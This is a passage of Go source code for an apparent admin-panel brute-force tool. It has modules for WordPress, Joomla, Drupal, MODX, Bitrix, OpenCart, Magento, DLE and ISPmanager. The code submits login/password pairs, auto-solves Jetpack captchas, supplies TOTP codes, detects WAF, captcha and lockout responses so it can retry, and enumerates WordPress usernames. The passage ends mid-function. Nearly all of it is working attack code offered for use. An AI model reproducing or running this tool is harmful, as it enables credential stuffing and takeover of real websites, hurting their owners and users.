package main

import (
	"context"
	"encoding/json"
	"fmt"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"
)

func itoa(i int) string { return strconv.Itoa(i) }

type Module interface {
	Name() string
	DefaultPath() string
	Prepare(ctx context.Context, c *Client, rawURL string) (*Prepared, error)
	Attempt(ctx context.Context, c *Client, prep *Prepared, login, password string) Outcome
	SetAuth(totp, otp string)
	OTPCodes() []string
}

type BaseModule struct {
	totpSecret string
	otpCode    string
}

func (b *BaseModule) SetAuth(totp, otp string) { b.totpSecret = totp; b.otpCode = otp }

func (b *BaseModule) OTPCodes() []string {
	out := []string{}
	if strings.TrimSpace(b.otpCode) != "" {
		out = append(out, strings.TrimSpace(b.otpCode))
	}
	if b.totpSecret != "" {
		for _, c := range generateTOTPCodes(b.totpSecret, time.Now(), 1) {
			dup := false
			for _, x := range out {
				if x == c {
					dup = true
					break
				}
			}
			if !dup {
				out = append(out, c)
			}
		}
	}
	return out
}

type ModuleUnsupported struct{ Detail string }

func (e *ModuleUnsupported) Error() string { return e.Detail }

type ModuleBlocked struct {
	RetryAfter float64
	Detail     string
}

func (e *ModuleBlocked) Error() string { return e.Detail }

var wafMarkers = []string{
	"just a moment...", "attention required! | cloudflare", "cf-chl", "cf-turnstile",
	"challenges.cloudflare.com", "g-recaptcha", "h-captcha", "hcaptcha.com",
	"captcha-delivery.com", "px-captcha", "access denied", "request blocked",
}

var jsChallengeMarkers = []string{
	"just a moment...", "checking your browser", "enable javascript and cookies to continue",
	"cf-browser-verification", "cf_chl_opt", "__cf_chl", "challenge-platform",
	"ddos-guard", "sucuri website firewall", "incapsula incident", "request unsuccessful. incapsula",
	"px-captcha", "access to this page has been denied", "verify you are human",
	"please stand by, while we are checking your browser", "cf-turnstile-wrapper",
}

func hasWAFOrCaptcha(text string) string   { return containsAny(text, wafMarkers) }
func jsChallengeMarker(text string) string { return containsAny(text, jsChallengeMarkers) }

func classifyBlock(resp *Response, body string) *Outcome {
	if resp.StatusCode == 429 || resp.StatusCode == 503 {
		ra := resp.RetryAfter()
		if ra == 0 {
			ra = 3.0
		}
		o := Blocked("http "+itoa(resp.StatusCode), ra)
		o.Status = resp.StatusCode
		return &o
	}
	if resp.StatusCode == 403 {
		if m := hasWAFOrCaptcha(body); m != "" {
			ra := resp.RetryAfter()
			if ra == 0 {
				ra = 5.0
			}
			o := Blocked("403 waf:"+m, ra)
			o.Status = resp.StatusCode
			return &o
		}
	}
	return nil
}

func pathOf(raw string) string {
	if u, err := url.Parse(raw); err == nil {
		return u.Path
	}
	return raw
}

func baseOf(raw string) string {
	if u, err := url.Parse(raw); err == nil && u.Scheme != "" {
		return u.Scheme + "://" + u.Host
	}
	return strings.TrimRight(raw, "/")
}

// ---------------------------------------------------------------- WordPress

type WordPressModule struct{ BaseModule }

func (m *WordPressModule) Name() string        { return "wordpress" }
func (m *WordPressModule) DefaultPath() string { return "/wp-login.php" }

var wpBadMarkers = []string{
	"password is incorrect", `id="login_error"`, `id='login_error'`, `id="error-page"`,
	`id="reg_email"`, `id="reg_password"`, "incorrect_password", "forgot-password",
	"reauth=1", "unknown username", "invalid username", "the password you entered",
	"username or email address is required", "login failed",
}
var wpBlockMarkers = []string{"too many login attempts", "you have exceeded the login limit",
	"limit login attempts", "try again in a few minutes"}
var wpNonceRe = regexp.MustCompile(`(?i)<input[^>]*id=["']_wpnonce["'][^>]*>`)

func (m *WordPressModule) Prepare(ctx context.Context, c *Client, rawURL string) (*Prepared, error) {
	cands := []string{rawURL}
	if !strings.Contains(pathOf(rawURL), "wp-login.php") {
		base := baseOf(rawURL)
		cands = []string{strings.TrimRight(rawURL, "/") + "/wp-login.php", strings.TrimRight(rawURL, "/") + "/wp-admin/"}
		if base == "" {
			cands = []string{rawURL}
		}
	}
	lastStatus := 0
	for _, cand := range cands {
		r, err := c.Get(ctx, cand, map[string]string{"Cache-Control": "no-cache"})
		if err != nil {
			continue
		}
		lastStatus = r.StatusCode
		if r.StatusCode == 429 || r.StatusCode == 503 {
			ra := r.RetryAfter()
			if ra == 0 {
				ra = 3
			}
			return nil, &ModuleBlocked{RetryAfter: ra, Detail: "http " + itoa(r.StatusCode)}
		}
		form := parseLoginForm(r.Body, []string{"log", "pwd"})
		if form == nil {
			continue
		}
		hidden := collectFields(form.Inputs, nil, map[string]bool{"log": true, "pwd": true})
		expr := extractJetpackExpr(r.Body)
		meta := map[string]string{"base": r.URL}
		if expr != "" {
			meta["captcha"] = expr
			if ans, ok := safeEvalMath(expr); ok {
				meta["captcha_answer"] = strconv.Itoa(ans)
			}
		}
		action := strings.TrimSpace(form.Action)
		if action == "" {
			action = r.URL
		}
		return &Prepared{
			ActionURL: joinURL(r.URL, action), PageURL: r.URL, Hidden: hidden,
			FieldUser: "log", FieldPass: "pwd", Meta: meta, Inputs: form.Inputs,
		}, nil
	}
	return nil, &ModuleUnsupported{Detail: fmt.Sprintf("wp-login form tidak ditemukan (status %d)", lastStatus)}
}

func (m *WordPressModule) Attempt(ctx context.Context, c *Client, prep *Prepared, login, password string) Outcome {
	data := map[string]string{}
	for k, v := range prep.Hidden {
		data[k] = v
	}
	data[prep.FieldUser] = login
	data[prep.FieldPass] = password
	if _, ok := data["wp-submit"]; !ok {
		data["wp-submit"] = "Log In"
	}
	data["testcookie"] = "1"
	if prep.Meta["captcha"] != "" {
		data["jetpack_protect_answer"] = ""
		if ans := prep.Meta["captcha_answer"]; ans != "" {
			data["jetpack_protect_num"] = ans
		}
	}
	r, err := c.PostForm(ctx, prep.ActionURL, data, postHeaders(prep))
	if err != nil {
		return Err("http error")
	}
	body := r.Body
	if blk := classifyBlock(r, body); blk != nil {
		return *blk
	}
	if o := handleOTPStep(ctx, m.OTPCodes(), c, r, body, prep); o != nil {
		return *o
	}
	low := strings.ToLower(body)
	if containsAny(body, wpBlockMarkers) != "" {
		o := Blocked("wp login limit", 10.0)
		o.Status = r.StatusCode
		return o
	}
	final := strings.ToLower(r.URL)
	if containsAny(body, wpBadMarkers) != "" ||
		strings.Contains(final, "incorrect_password") || strings.Contains(final, "forgot-password") ||
		strings.Contains(final, "reauth=1") {
		o := Bad("wp login error marker")
		o.Status = r.StatusCode
		return o
	}
	if strings.Contains(body, "jetpack_protect_answer") {
		o := TokenRefresh("jetpack captcha refresh")
		o.Status = r.StatusCode
		return o
	}
	if len(wpNonceRe.FindAllString(body, -1)) == 1 {
		o := Good("wp _wpnonce")
		o.Status = r.StatusCode
		return o
	}
	if strings.Contains(final, "wp-admin") || strings.Contains(low, "wpadminbar") || strings.Contains(low, "wp-admin-bar") {
		o := Good("wp dashboard")
		o.Status = r.StatusCode
		return o
	}
	if hasWAFOrCaptcha(body) != "" && !strings.Contains(final, "login") {
		o := Blocked("waf/captcha", 5.0)
		o.Status = r.StatusCode
		return o
	}
	if isLoginFormPresent(body, []string{"log", "pwd"}) {
		o := Bad("wp form still present")
		o.Status = r.StatusCode
		return o
	}
	if r.StatusCode >= 400 {
		o := Err("http " + itoa(r.StatusCode))
		o.Status = r.StatusCode
		return o
	}
	o := Bad("wp unknown")
	o.Status = r.StatusCode
	return o
}

func enumerateAuthors(ctx context.Context, c *Client, rawURL string, maxAuthors int) []string {
	base := baseOf(rawURL)
	found := []string{}
	seen := map[string]bool{}
	add := func(name string) {
		name = strings.TrimSpace(name)
		if name != "" && !seen[strings.ToLower(name)] {
			seen[strings.ToLower(name)] = true
			found = append(found, name)
		}
	}
	if r, err := c.Get(ctx, base+"/wp-json/wp/v2/users?per_page=100", nil); err == nil && r.StatusCode == 200 {
		var arr []map[string]any
		if json.Unmarshal([]byte(r.Body), &arr) == nil {
			for _, u := range arr {
				for _, key := range []string{"slug", "name"} {
					if v, ok := u[key].(string); ok && v != "" {
						if dec, err := url.QueryUnescape(v); err == nil {
							add(dec)
						} else {
							add(v)
						}
						break
					}
				}
			}
		}
	}
	siteTitle := ""
	if rh, err := c.Get(ctx, base+"/", nil); err == nil {
		if m := regexp.MustCompile(`(?is)<title[^>]*>(.*?)</title>`).FindStringSubmatch(rh.Body); len(m) > 1 {
			siteTitle = strings.ToLower(strings.TrimSpace(regexp.MustCompile(`\s+`).ReplaceAllString(m[1], " ")))
		}
	}
	emptyStreak := 0
	authorRe := regexp.MustCompile(`/author/([^/]+)/?`)
	titleRe := regexp.MustCompile(`(?is)<title[^>]*>(.*?)</title>`)
	for n := 1; n <= maxAuthors; n++ {
		got := ""
		r, err := c.Get(ctx, fmt.Sprintf("%s/?author=%d", base, n), nil)
		if err != nil {
			continue
		}
		p := pathOf(r.URL)
		if m := authorRe.FindStringSubmatch(p); len(m) > 1 {
			if dec, err := url.QueryUnescape(m[1]); err == nil {
				got = dec
			} else {
				got = m[1]
			}
		}
		if got == "" {
			if m := titleRe.FindStringSubmatch(r.Body); len(m) > 1 {
				title := strings.TrimSpace(regexp.MustCompile(`\s+`).ReplaceAllString(m[1], " "))
				for _, sep := range []string{"&#8212;", "&#8211;", " — ", " – ", " | ", " - "} {
					if i := strings.Index(title, sep); i >= 0 {
						title = strings.TrimSpace(title[:i])
						break
					}
				}
				lt := strings.ToLower(title)
				if title != "" && lt != siteTitle && !strings.Contains(lt, "author") &&
					!strings.Contains(lt, "404") && !strings.Contains(lt, "not found") {
					got = title
				}
			}
		}
		if got != "" {
			add(got)
			emptyStreak = 0
		} else {
			emptyStreak++
			if emptyStreak >= 2 {
				break
			}
		}
	}
	return found
}

// -------------------------------------------------------------------- Joomla

type JoomlaModule struct{ BaseModule }

func (m *JoomlaModule) Name() string        { return "joomla" }
func (m *JoomlaModule) DefaultPath() string { return "/administrator/index.php" }

var joomlaBadMarkers = []string{
	`class="page-title">error`, `id="form-login"`, "(jerror)", ">404<",
	"username and password do not match", "incorrect username or password",
	"jauthentication", "invalid login", "login failed",
}
var joomlaGoodMarkers = []string{`<span class="logout">`, "task=logout", `id="mod-logout"`, "joomla-icon icon-logout"}

func (m *JoomlaModule) Prepare(ctx context.Context, c *Client, rawURL string) (*Prepared, error) {
	cands := []string{rawURL}
	if !strings.Contains(pathOf(rawURL), "/administrator") {
		cands = []string{strings.TrimRight(rawURL, "/") + "/administrator/index.php",
			strings.TrimRight(rawURL, "/") + "/administrator/"}
	}
	for _, cand := range cands {
		r, err := c.Get(ctx, cand, nil)
		if err != nil {
			continue
		}
		if r.StatusCode == 429 || r.StatusCode == 503 {
			ra := r.RetryAfter()
			if ra == 0 {
				ra = 3
			}
			return nil, &ModuleBlocked{RetryAfter: ra, Detail: "http " + itoa(r.StatusCode)}
		}
		form := parseLoginForm(r.Body, []string{"username", "passwd"})
		if form == nil {
			continue
		}
		hidden := collectFields(form.Inputs, nil, map[string]bool{"username": true, "passwd": true})
		if _, ok := hidden["option"]; !ok {
			hidden["option"] = "com_login"
		}
		if _, ok := hidden["task"]; !ok {
			hidden["task"] = "login"
		}
		action := strings.TrimSpace(form.Action)
		if action == "" {
			action = r.URL
		}
		return &Prepared{ActionURL: joinURL(r.URL, action), PageURL: r.URL, Hidden: hidden,
			FieldUser: "username", FieldPass: "passwd", Inputs: form.Inputs}, nil
	}
	return nil, &ModuleUnsupported{Detail: "form login Joomla (username/passwd) tidak ditemukan"}
}

func (m *JoomlaModule) Attempt(ctx context.Context, c *Client, prep *Prepared, login, password string) Outcome {
	data := map[string]string{}
	for k, v := range prep.Hidden {
		data[k] = v
	}
	data[prep.FieldUser] = login
	data[prep.FieldPass] = password
	r, err := c.PostForm(ctx, prep.ActionURL, data, postHeaders(prep))
	if err != nil {
		return Err("http error")
	}
	body := r.Body
	if blk := classifyBlock(r, body); blk != nil {
		return *blk
	}
	if o := handleOTPStep(ctx, m.OTPCodes(), c, r, body, prep); o != nil {
		return *o
	}
	low := strings.ToLower(body)
	for _, tm := range []string{"invalid token", "jsession::checktoken", "session expired", "token has expired", "invalid security token"} {
		if strings.Contains(low, tm) {
			o := TokenRefresh("joomla token")
			o.Status = r.StatusCode
			return o
		}
	}
	if bad := containsAny(body, joomlaBadMarkers); bad != "" {
		o := Bad("joomla:" + bad)
		o.Status = r.StatusCode
		return o
	}
	if containsAny(body, joomlaGoodMarkers) != "" {
		o := Good("joomla logout marker")
		o.Status = r.StatusCode
		return o
	}
	if strings.Contains(strings.ToLower(r.URL), "/administrator/") && !isLoginFormPresent(body, []string{"username", "passwd"}) {
		o := Good("joomla redirected")
		o.Status = r.StatusCode
		return o
	}
	if isLoginFormPresent(body, []string{"username", "passwd"}) {
		o := Bad("joomla form still present")
		o.Status = r.StatusCode
		return o
	}
	if r.StatusCode >= 400 {
		o := Err("http " + itoa(r.StatusCode))
		o.Status = r.StatusCode
		return o
	}
	o := Bad("joomla unknown")
	o.Status = r.StatusCode
	return o
}

// -------------------------------------------------------------------- Drupal

type DrupalModule struct{ BaseModule }

func (m *DrupalModule) Name() string        { return "drupal" }
func (m *DrupalModule) DefaultPath() string { return "/user/login" }

var drupalBadMarkers = []string{"unrecognized username or password", "sorry, unrecognized username or password",
	`id="login_error"`, "invalid username or password", "login failed"}
var drupalGoodMarkers = []string{`<a href="/logout"`, `href="/user/logout"`, `class="logout"`, `data-drupal-link-system-path="user/logout"`}

func (m *DrupalModule) Prepare(ctx context.Context, c *Client, rawURL string) (*Prepared, error) {
	cands := []string{rawURL}
	p := pathOf(rawURL)
	if !strings.Contains(p, "/user/login") && strings.TrimRight(p, "/") != "/user" {
		cands = []string{strings.TrimRight(rawURL, "/") + "/user/login", strings.TrimRight(rawURL, "/") + "/user"}
	}
	for _, cand := range cands {
		r, err := c.Get(ctx, cand, nil)
		if err != nil {
			continue
		}
		if r.StatusCode == 429 || r.StatusCode == 503 {
			ra := r.RetryAfter()
			if ra == 0 {
				ra = 3
			}
			return nil, &ModuleBlocked{RetryAfter: ra, Detail: "http " + itoa(r.StatusCode)}
		}
		form := parseLoginForm(r.Body, []string{"name", "pass"})
		if form == nil {
			continue
		}
		hidden := collectFields(form.Inputs, nil, map[string]bool{"name": true, "pass": true})
		if _, ok := hidden["op"]; !ok {
			hidden["op"] = "Log in"
		}
		action := strings.TrimSpace(form.Action)
		if action == "" {
			action = r.URL
		}
		return &Prepared{ActionURL: joinURL(r.URL, action), PageURL: r.URL, Hidden: hidden,
			FieldUser: "name", FieldPass: "pass", Meta: map[string]string{"base": r.URL}, Inputs: form.Inputs}, nil
	}
	return nil, &ModuleUnsupported{Detail: "form login Drupal (name/pass) tidak ditemukan"}
}

func (m *DrupalModule) Attempt(ctx context.Context, c *Client, prep *Prepared, login, password string) Outcome {
	data := map[string]string{}
	for k, v := range prep.Hidden {
		data[k] = v
	}
	data[prep.FieldUser] = login
	data[prep.FieldPass] = password
	if _, ok := data["op"]; !ok {
		data["op"] = "Log in"
	}
	r, err := c.PostForm(ctx, prep.ActionURL, data, postHeaders(prep))
	if err != nil {
		return Err("http error")
	}
	body := r.Body
	if blk := classifyBlock(r, body); blk != nil {
		return *blk
	}
	if o := handleOTPStep(ctx, m.OTPCodes(), c, r, body, prep); o != nil {
		return *o
	}
	if containsAny(body, drupalBadMarkers) != "" {
		o := Bad("drupal error marker")
		o.Status = r.StatusCode
		return o
	}
	if containsAny(body, drupalGoodMarkers) != "" {
		o := Good("drupal logout link")
		o.Status = r.StatusCode
		return o
	}
	finalPath := strings.ToLower(pathOf(r.URL))
	if !strings.Contains(finalPath, "/user/login") && !isLoginFormPresent(body, []string{"name", "pass"}) {
		if r.StatusCode < 400 && finalPath != "" && finalPath != "/" {
			o := Good("drupal redirected")
			o.Status = r.StatusCode
			return o
		}
	}
	if isLoginFormPresent(body, []string{"name", "pass"}) {
		o := Bad("drupal form still present")
		o.Status = r.StatusCode
		return o
	}
	if r.StatusCode >= 400 {
		o := Err("http " + itoa(r.StatusCode))
		o.Status = r.StatusCode
		return o
	}
	o := Bad("drupal unknown")
	o.Status = r.StatusCode
	return o
}

// ---------------------------------------------------------------------- MODX

type ModxModule struct{ BaseModule }

func (m *ModxModule) Name() string        { return "modx" }
func (m *ModxModule) DefaultPath() string { return "/manager/" }

func (m *ModxModule) Prepare(ctx context.Context, c *Client, rawURL string) (*Prepared, error) {
	cands := []string{rawURL}
	if !strings.Contains(pathOf(rawURL), "/manager") {
		cands = []string{strings.TrimRight(rawURL, "/") + "/manager/", strings.TrimRight(rawURL, "/") + "/manager"}
	}
	for _, cand := range cands {
		r, err := c.Get(ctx, cand, nil)
		if err != nil {
			continue
		}
		if r.StatusCode == 429 || r.StatusCode == 503 {
			ra := r.RetryAfter()
			if ra == 0 {
				ra = 3
			}
			return nil, &ModuleBlocked{RetryAfter: ra, Detail: "http " + itoa(r.StatusCode)}
		}
		form := parseLoginForm(r.Body, []string{"username", "password"})
		if form == nil {
			continue
		}
		hidden := collectFields(form.Inputs, nil, map[string]bool{"username": true, "password": true})
		if _, ok := hidden["login"]; !ok {
			hidden["login"] = "1"
		}
		action := strings.TrimSpace(form.Action)
		if action == "" {
			action = r.URL
		}
		return &Prepared{ActionURL: joinURL(r.URL, action), PageURL: r.URL, Hidden: hidden,
			FieldUser: "username", FieldPass: "password", Inputs: form.Inputs}, nil
	}
	return nil, &ModuleUnsupported{Detail: "form login MODX (username/password) tidak ditemukan"}
}

func (m *ModxModule) Attempt(ctx context.Context, c *Client, prep *Prepared, login, password string) Outcome {
	data := map[string]string{}
	for k, v := range prep.Hidden {
		data[k] = v
	}
	data[prep.FieldUser] = login
	data[prep.FieldPass] = password
	if _, ok := data["login"]; !ok {
		data["login"] = "1"
	}
	r, err := c.PostForm(ctx, prep.ActionURL, data, postHeaders(prep))
	if err != nil {
		return Err("http error")
	}
	body := r.Body
	if blk := classifyBlock(r, body); blk != nil {
		return *blk
	}
	if o := handleOTPStep(ctx, m.OTPCodes(), c, r, body, prep); o != nil {
		return *o
	}
	low := strings.ToLower(body)
	if strings.Contains(low, "modx.logout()") {
		o := Good("modx logout marker")
		o.Status = r.StatusCode
		return o
	}
	for _, bm := range []string{"incorrect username or password", "invalid username", "login failed", "user not found"} {
		if strings.Contains(low, bm) {
			o := Bad("modx error marker")
			o.Status = r.StatusCode
			return o
		}
	}
	if isLoginFormPresent(body, []string{"username", "password"}) {
		o := Bad("modx form still present")
		o.Status = r.StatusCode
		return o
	}
	if strings.Contains(strings.ToLower(r.URL), "/manager/") && strings.Contains(low, "modx") && r.StatusCode < 400 {
		o := Good("modx redirected")
		o.Status = r.StatusCode
		return o
	}
	if r.StatusCode >= 400 {
		o := Err("http " + itoa(r.StatusCode))
		o.Status = r.StatusCode
		return o
	}
	o := Bad("modx unknown")
	o.Status = r.StatusCode
	return o
}

// -------------------------------------------------------------------- Bitrix

type BitrixModule struct{ BaseModule }

func (m *BitrixModule) Name() string        { return "bitrix" }
func (m *BitrixModule) DefaultPath() string { return "/bitrix/admin/index.php" }

func (m *BitrixModule) Prepare(ctx context.Context, c *Client, rawURL string) (*Prepared, error) {
	cands := []string{rawURL}
	if !strings.Contains(pathOf(rawURL), "bitrix") {
		cands = []string{strings.TrimRight(rawURL, "/") + "/bitrix/admin/index.php"}
	}
	for _, cand := range cands {
		r, err := c.Get(ctx, cand, nil)
		if err != nil {
			continue
		}
		if r.StatusCode == 429 || r.StatusCode == 503 {
			ra := r.RetryAfter()
			if ra == 0 {
				ra = 3
			}
			return nil, &ModuleBlocked{RetryAfter: ra, Detail: "http " + itoa(r.StatusCode)}
		}
		form := parseLoginForm(r.Body, []string{"USER_LOGIN", "USER_PASSWORD"})
		if form == nil {
			continue
		}
		hidden := collectFields(form.Inputs, nil, map[string]bool{"USER_LOGIN": true, "USER_PASSWORD": true})
		if _, ok := hidden["TYPE"]; !ok {
			hidden["TYPE"] = "AUTH"
		}
		action := strings.TrimSpace(form.Action)
		if action == "" {
			action = r.URL
		}
		action = joinURL(r.URL, action)
		if !strings.Contains(action, "login=yes") {
			if strings.Contains(action, "?") {
				action += "&login=yes"
			} else {
				action += "?login=yes"
			}
		}
		return &Prepared{ActionURL: action, PageURL: r.URL, Hidden: hidden,
			FieldUser: "USER_LOGIN", FieldPass: "USER_PASSWORD", Meta: map[string]string{"base": r.URL}, Inputs: form.Inputs}, nil
	}
	return nil, &ModuleUnsupported{Detail: "form login Bitrix (USER_LOGIN/USER_PASSWORD) tidak ditemukan"}
}

func (m *BitrixModule) Attempt(ctx context.Context, c *Client, prep *Prepared, login, password string) Outcome {
	data := map[string]string{}
	for k, v := range prep.Hidden {
		data[k] = v
	}
	data[prep.FieldUser] = login
	data[prep.FieldPass] = password
	if data["TYPE"] == "" {
		data["TYPE"] = "AUTH"
	}
	r, err := c.PostForm(ctx, prep.ActionURL, data, postHeaders(prep))
	if err != nil {
		return Err("http error")
	}
	body := r.Body
	if blk := classifyBlock(r, body); blk != nil {
		return *blk
	}
	if o := handleOTPStep(ctx, m.OTPCodes(), c, r, body, prep); o != nil {
		return *o
	}
	low := strings.ToLower(body)
	if strings.Contains(low, "setauthresult(false)") {
		o := Good("bitrix setAuthResult(false)")
		o.Status = r.StatusCode
		return o
	}
	for _, bm := range []string{"incorrect login or password", "login or password", "authorization error"} {
		if strings.Contains(low, bm) {
			if isLoginFormPresent(body, []string{"USER_LOGIN", "USER_PASSWORD"}) {
				o := Bad("bitrix error marker")
				o.Status = r.StatusCode
				return o
			}
		}
	}
	final := strings.ToLower(r.URL)
	if strings.Contains(final, "/bitrix/admin/") && !strings.Contains(final, "login") && r.StatusCode < 400 {
		if strings.Contains(low, "adm-workarea") || strings.Contains(low, "bx-admin") || strings.Contains(low, "workarea") {
			o := Good("bitrix dashboard")
			o.Status = r.StatusCode
			return o
		}
	}
	if isLoginFormPresent(body, []string{"USER_LOGIN", "USER_PASSWORD"}) {
		o := Bad("bitrix form still present")
		o.Status = r.StatusCode
		return o
	}
	if r.StatusCode >= 400 {
		o := Err("http " + itoa(r.StatusCode))
		o.Status = r.StatusCode
		return o
	}
	o := Bad("bitrix unknown")
	o.Status = r.StatusCode
	return o
}

// ------------------------------------------------------------------ OpenCart

type OpencartModule struct{ BaseModule }

func (m *OpencartModule) Name() string        { return "opencart" }
func (m *OpencartModule) DefaultPath() string { return "/admin/index.php" }

func (m *OpencartModule) Prepare(ctx context.Context, c *Client, rawURL string) (*Prepared, error) {
	r, err := c.Get(ctx, rawURL, nil)
	if err != nil {
		return nil, &ModuleUnsupported{Detail: "http error"}
	}
	if r.StatusCode == 429 || r.StatusCode == 503 {
		ra := r.RetryAfter()
		if ra == 0 {
			ra = 3
		}
		return nil, &ModuleBlocked{RetryAfter: ra, Detail: "http " + itoa(r.StatusCode)}
	}
	form := parseLoginForm(r.Body, []string{"login[username]", "login[password]"})
	if form == nil {
		return nil, &ModuleUnsupported{Detail: "form login OpenCart tidak ditemukan"}
	}
	hidden := collectFields(form.Inputs, nil, map[string]bool{"login[username]": true, "login[password]": true})
	action := strings.TrimSpace(form.Action)
	if action == "" {
		action = r.URL
	}
	return &Prepared{ActionURL: joinURL(r.URL, action), PageURL: r.URL, Hidden: hidden,
		FieldUser: "login[username]", FieldPass: "login[password]", Inputs: form.Inputs}, nil
}

func (m *OpencartModule) Attempt(ctx context.Context, c *Client, prep *Prepared, login, password string) Outcome {
	data := map[string]string{}
	for k, v := range prep.Hidden {
		data[k] = v
	}
	data[prep.FieldUser] = login
	data[prep.FieldPass] = password
	r, err := c.PostForm(ctx, prep.ActionURL, data, postHeaders(prep))
	if err != nil {
		return Err("http error")
	}
	body := r.Body
	if blk := classifyBlock(r, body); blk != nil {
		return *blk
	}
	if o := handleOTPStep(ctx, m.OTPCodes(), c, r, body, prep); o != nil {
		return *o
	}
	if containsAny(body, []string{"no match for username and/or password", "invalid username or password", "warning: no match"}) != "" {
		o := Bad("opencart error marker")
		o.Status = r.StatusCode
		return o
	}
	for _, in := range parseInputs(body) {
		if in.Name == "login[username]" || in.Name == "login[password]" {
			o := Bad("opencart form still present")
			o.Status = r.StatusCode
			return o
		}
	}
	if r.StatusCode >= 400 {
		o := Err("http " + itoa(r.StatusCode))
		o.Status = r.StatusCode
		return o
	}
	o := Good("opencart dashboard")
	o.Status = r.StatusCode
	return o
}

// ------------------------------------------------------------------- Magento

type MagentoModule struct{ BaseModule }

func (m *MagentoModule) Name() string        { return "magento" }
func (m *MagentoModule) DefaultPath() string { return "/admin/" }

func (m *MagentoModule) Prepare(ctx context.Context, c *Client, rawURL string) (*Prepared, error) {
	r, err := c.Get(ctx, rawURL, nil)
	if err != nil {
		return nil, &ModuleUnsupported{Detail: "http error"}
	}
	if r.StatusCode == 429 || r.StatusCode == 503 {
		ra := r.RetryAfter()
		if ra == 0 {
			ra = 3
		}
		return nil, &ModuleBlocked{RetryAfter: ra, Detail: "http " + itoa(r.StatusCode)}
	}
	form := parseLoginForm(r.Body, []string{"username", "password"})
	if form == nil {
		return nil, &ModuleUnsupported{Detail: "form login Magento tidak ditemukan"}
	}
	hidden := collectFields(form.Inputs, nil, map[string]bool{"username": true, "password": true})
	action := strings.TrimSpace(form.Action)
	if action == "" {
		action = r.URL
	}
	return &Prepared{ActionURL: joinURL(r.URL, action), PageURL: r.URL, Hidden: hidden,
		FieldUser: "username", FieldPass: "password", Inputs: form.Inputs}, nil
}

func (m *MagentoModule) Attempt(ctx context.Context, c *Client, prep *Prepared, login, password string) Outcome {
	data := map[string]string{}
	for k, v := range prep.Hidden {
		data[k] = v
	}
	data[prep.FieldUser] = login
	data[prep.FieldPass] = password
	r, err := c.PostForm(ctx, prep.ActionURL, data, postHeaders(prep))
	if err != nil {
		return Err("http error")
	}
	body := r.Body
	if blk := classifyBlock(r, body); blk != nil {
		return *blk
	}
	if o := handleOTPStep(ctx, m.OTPCodes(), c, r, body, prep); o != nil {
		return *o
	}
	low := strings.ToLower(body)
	if strings.Contains(low, "invalid form key") || (strings.Contains(low, "form key") && strings.Contains(low, "invalid")) {
		o := TokenRefresh("magento form_key")
		o.Status = r.StatusCode
		return o
	}
	for _, bm := range []string{"invalid login or password", "account is temporarily disabled", "incorrect username or password"} {
		if strings.Contains(low, bm) {
			o := Bad("magento error marker")
			o.Status = r.StatusCode
			return o
		}
	}
	for _, in := range parseInputs(body) {
		if in.Name == "username" || in.Name == "password" {
			o := Bad("magento form still present")
			o.Status = r.StatusCode
			return o
		}
	}
	if r.StatusCode >= 400 {
		o := Err("http " + itoa(r.StatusCode))
		o.Status = r.StatusCode
		return o
	}
	o := Good("magento dashboard")
	o.Status = r.StatusCode
	return o
}

// ----------------------------------------------------------------------- DLE

type DleModule struct{ BaseModule }

func (m *DleModule) Name() string        { return "dle" }
func (m *DleModule) DefaultPath() string { return "/admin.php" }

func (m *DleModule) Prepare(ctx context.Context, c *Client, rawURL string) (*Prepared, error) {
	r, err := c.Get(ctx, rawURL, nil)
	if err != nil {
		return nil, &ModuleUnsupported{Detail: "http error"}
	}
	if r.StatusCode == 429 || r.StatusCode == 503 {
		ra := r.RetryAfter()
		if ra == 0 {
			ra = 3
		}
		return nil, &ModuleBlocked{RetryAfter: ra, Detail: "http " + itoa(r.StatusCode)}
	}
	form := parseLoginForm(r.Body, []string{"username", "password"})
	if form == nil {
		return nil, &ModuleUnsupported{Detail: "form login DLE (username/password) tidak ditemukan"}
	}
	hidden := collectFields(form.Inputs, nil, map[string]bool{"username": true, "password": true})
	action := strings.TrimSpace(form.Action)
	if action == "" {
		action = r.URL
	}
	return &Prepared{ActionURL: joinURL(r.URL, action), PageURL: r.URL, Hidden: hidden,
		FieldUser: "username", FieldPass: "password", Inputs: form.Inputs}, nil
}

func (m *DleModule) Attempt(ctx context.Context, c *Client, prep *Prepared, login, password string) Outcome {
	data := map[string]string{}
	for k, v := range prep.Hidden {
		data[k] = v
	}
	data[prep.FieldUser] = login
	data[prep.FieldPass] = password
	r, err := c.PostForm(ctx, prep.ActionURL, data, postHeaders(prep))
	if err != nil {
		return Err("http error")
	}
	body := r.Body
	if blk := classifyBlock(r, body); blk != nil {
		return *blk
	}
	if o := handleOTPStep(ctx, m.OTPCodes(), c, r, body, prep); o != nil {
		return *o
	}
	low := strings.ToLower(body)
	if strings.Contains(low, `"login-error"`) || strings.Contains(low, "login-error") {
		o := Bad("dle login-error")
		o.Status = r.StatusCode
		return o
	}
	for _, bm := range []string{"incorrect login or password", "wrong login or password", "incorrect username or password"} {
		if strings.Contains(low, bm) {
			o := Bad("dle error marker")
			o.Status = r.StatusCode
			return o
		}
	}
	if isLoginFormPresent(body, []string{"username", "password"}) {
		o := Bad("dle form still present")
		o.Status = r.StatusCode
		return o
	}
	if r.StatusCode >= 400 {
		o := Err("http " + itoa(r.StatusCode))
		o.Status = r.StatusCode
		return o
	}
	o := Good("dle logged in")
	o.Status = r.StatusCode
	return o
}

// ----------------------------------------------------------------------- ISP

type IspModule struct{ BaseModule }

func (m *IspModule) Name() string        { return "isp" }
func (m *IspModule) DefaultPath() string { return "/ispmgr" }

var ispGoodMarkers = []string{">logout<", ">выход<", `href="/logout"`, `href='/logout'`,
	`action="/logout"`, "ispmgr?func=logout", "logout.php"}
var ispBadMarkers = []string{"incorrect username or password", "wrong password", "invalid login",
	"login failed", "access denied", "incorrect login", "auth failed"}

func (m *IspModule) Prepare(ctx context.Context, c *Client, rawURL string) (*Prepared, error) {
	r, err := c.Get(ctx, rawURL, nil)
	if err != nil {
		return nil, &ModuleUnsupported{Detail: "http error"}
	}
	if r.StatusCode == 429 || r.StatusCode == 503 {
		ra := r.RetryAfter()
		if ra == 0 {
			ra = 3
		}
		return nil, &ModuleBlocked{RetryAfter: ra, Detail: "http " + itoa(r.StatusCode)}
	}
	form := parseLoginForm(r.Body, nil)
	if form == nil {
		return nil, &ModuleUnsupported{Detail: "form login ISP tidak ditemukan"}
	}
	passField, userField := "", ""
	for _, in := range form.Inputs {
		if in.Type == "password" && passField == "" {
			passField = in.Name
		}
	}
